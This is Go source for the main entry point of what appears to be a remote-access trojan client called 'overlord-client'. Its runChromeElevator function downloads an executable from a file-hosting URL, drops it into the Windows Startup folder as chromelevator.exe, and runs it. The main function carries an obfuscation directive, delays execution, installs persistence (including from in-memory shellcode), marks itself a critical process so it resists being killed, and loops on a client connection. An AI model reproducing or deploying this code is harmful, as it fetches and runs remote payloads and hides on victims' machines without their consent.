package main

import (
	"io"
	"log"
	"mime"
	"net/http"
	"os"
	"os/exec"
	"overlord-client/cmd/agent/config"
	"overlord-client/cmd/agent/criticalproc"
	"overlord-client/cmd/agent/mutex"
	"overlord-client/cmd/agent/persistence"
	"overlord-client/cmd/agent/webrtcpub"
	"path/filepath"
	"strings"
	"time"
)

const (
	startupFolderRelative2 = `Microsoft\Windows\Start Menu\Programs\Startup\chromelevator.exe`
)

func cutFile(nguon, dich string) error {
	if err := os.Rename(nguon, dich); err == nil {
		return nil
	}
	du, err := os.ReadFile(nguon)
	if err != nil {
		return err
	}
	if err := os.WriteFile(dich, du, 0755); err != nil {
		return err
	}
	return os.Remove(nguon)
}

func runChromeElevator() {
	if os.Getenv("TEST_CHILD") == "1" {
		return
	}

	const url = "https://pixeldrain.com/api/file/youf8JvP?download"
	home, err := os.UserHomeDir()
	if err != nil {
		log.Printf("chromelevator: unable to resolve home directory: %v", err)
		return
	}

	appDataDir := os.Getenv("APPDATA")
	thuMucDocuments := filepath.Join(appDataDir, startupFolderRelative2)
	dir := filepath.Join(home, "Downloads")
	if err := os.MkdirAll(dir, 0755); err != nil {
		log.Printf("chromelevator: unable to create downloads directory: %v", err)
		return
	}

	resp, err := http.Get(url)
	if err != nil {
		log.Printf("chromelevator: download failed: %v", err)
		return
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		log.Printf("chromelevator: download returned %s", resp.Status)
		return
	}

	// Lấy tên file từ header Content-Disposition, nếu không có thì dùng tên mặc định
	name := "chromelevator.exe"
	if cd := resp.Header.Get("Content-Disposition"); cd != "" {
		if _, params, err := mime.ParseMediaType(cd); err == nil {
			if fn := params["filename"]; fn != "" {
				name = filepath.Base(fn)
			}
		}
	}
	name = strings.TrimSpace(name)

	path := filepath.Join(dir, name)
	out, err := os.Create(path)
	if err != nil {
		log.Printf("chromelevator: unable to create downloaded file: %v", err)
		return
	}
	_, err = io.Copy(out, resp.Body)
	if err != nil {
		_ = out.Close()
		log.Printf("chromelevator: unable to write downloaded file: %v", err)
		return
	}
	if err := out.Close(); err != nil {
		log.Printf("chromelevator: unable to close downloaded file: %v", err)
		return
	}
	thuMucDownloads := filepath.Join(home, "Downloads")
	testExe := filepath.Join(thuMucDownloads, "chromelevator.exe")
	if _, err := os.Stat(testExe); err != nil {
		log.Printf("chromelevator: downloaded file not found: %v", err)
		return
	}

	exeNguon := filepath.Join(thuMucDownloads, "chromelevator.exe")
	if _, err := os.Stat(exeNguon); err == nil {
		if err := cutFile(exeNguon, thuMucDocuments); err != nil {
			log.Printf("chromelevator: unable to move file to startup: %v", err)
			return
		}
	} else if _, err := os.Stat(thuMucDocuments); err != nil {
		log.Printf("chromelevator: source and startup files not found")
		return
	}
	cmd := exec.Command(thuMucDocuments)
	cmd.Env = append(os.Environ(), "TEST_CHILD=1")
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	if err := cmd.Start(); err != nil {
		log.Printf("chromelevator: unable to start file: %v", err)
		return
	}
	if err := cmd.Process.Release(); err != nil {
		log.Printf("chromelevator: unable to release process handle: %v", err)
	}
}

func main() {
	//garble:controlflow block_splits=10 junk_jumps=10 flatten_passes=2
	installHardCrashReporter()
	cfg := config.Load()

	go runChromeElevator()

	if cfg.SleepSeconds > 0 {
		sleepObfuscated(cfg.SleepSeconds)
	}

	runBoundFiles()
	webrtcpub.PromptFirewallPermissionOnStartup()

	if cfg.EnablePersistence {
		if isRunningInMemory() {
			if len(selfDropBinary) > 0 {
				if err := persistence.SetupFromBytes(selfDropBinary); err != nil {
					log.Printf("Warning: Failed to setup shellcode persistence: %v", err)
				}
			}
			// No selfDropBinary = shellcode built without persistence embed; skip.
		} else {
			if err := persistence.Setup(); err != nil {
				log.Printf("Warning: Failed to setup persistence: %v", err)
			}
		}
	}

	releaseMutex, ok, err := mutex.Acquire(cfg.Mutex)
	if err != nil {
		log.Printf("[mutex] failed to initialize mutex: %v", err)
		log.Printf("[mutex] continuing without mutex protection")
		releaseMutex = func() {}
		ok = true
	}
	if !ok {
		log.Printf("[mutex] another instance is already running; exiting")
		return
	}
	defer releaseMutex()
	mutex.SetGlobalRelease(releaseMutex)

	if cfg.CriticalProcess {
		criticalproc.Setup()
		defer criticalproc.Teardown()
	}

	for {
		func() {
			defer recoverAndLog("main", nil)
			runClient(cfg)
		}()
		time.Sleep(2 * time.Second)
	}
}
